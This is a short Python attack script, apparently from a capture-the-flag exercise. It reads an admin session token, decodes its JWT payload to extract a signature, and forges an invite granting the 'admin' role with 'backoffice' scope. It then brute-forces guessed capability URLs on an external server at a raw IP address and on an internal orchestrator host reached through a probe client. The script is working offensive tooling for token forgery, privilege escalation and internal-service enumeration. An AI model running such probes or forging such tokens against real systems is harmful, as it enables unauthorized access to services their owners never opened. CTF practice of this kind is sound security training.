import sys,time,json,base64,urllib.request,urllib.error
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
from invite_client import make_invite
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
SIG=json.loads(base64.urlsafe_b64decode(ADMIN.split('.')[1]+'='*(-len(ADMIN.split('.')[1])%4)))["adm_sig"]
INV=make_invite({"email":"agent72@example.com","role":"admin","scope":"backoffice","exp":int(time.time())+3600})
OP=token("operator")
def edge_get(p):
    req=urllib.request.Request(B+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=10) as r: return r.status, r.read(300)
    except urllib.error.HTTPError as e: return e.code, e.read(300)
    except Exception as e: return -1, str(e)[:80].encode()
print("== capability URLs on edge ==", flush=True)
paths=[f"/{SIG}",f"/api/{SIG}",f"/r/{SIG}",f"/s/{SIG}",f"/b/{SIG}",f"/d/{SIG}",f"/{ADMIN}",f"/api/{ADMIN}",f"/{INV}",f"/api/{INV}",f"/r/{INV}",f"/s/{INV}",f"/room/{INV}",f"/enter/{INV}"]
for p in paths:
    st,b=edge_get(p)
    if st!=404 and b"404 Not Found" not in b and st!=-1:
        print("EDGE HIT",st,p[:70],b[:200],flush=True)
    time.sleep(0.6)
print("== capability URLs on orchestrator ==", flush=True)
opaths=[f"/{SIG}",f"/api/{SIG}",f"/r/{SIG}",f"/s/{SIG}",f"/b/{SIG}",f"/d/{SIG}",f"/{INV}",f"/api/{INV}",f"/r/{INV}",f"/s/{INV}",f"/room/{INV}",f"/enter/{INV}"]
for p in opaths:
    st,b=probe("http://orchestrator:9000"+p, OP)
    if '"status":404' not in b and "404 Not Found" not in b:
        print("ORCH HIT",p[:70],st,b[:200],flush=True)
    time.sleep(0.6)
print("DONE")
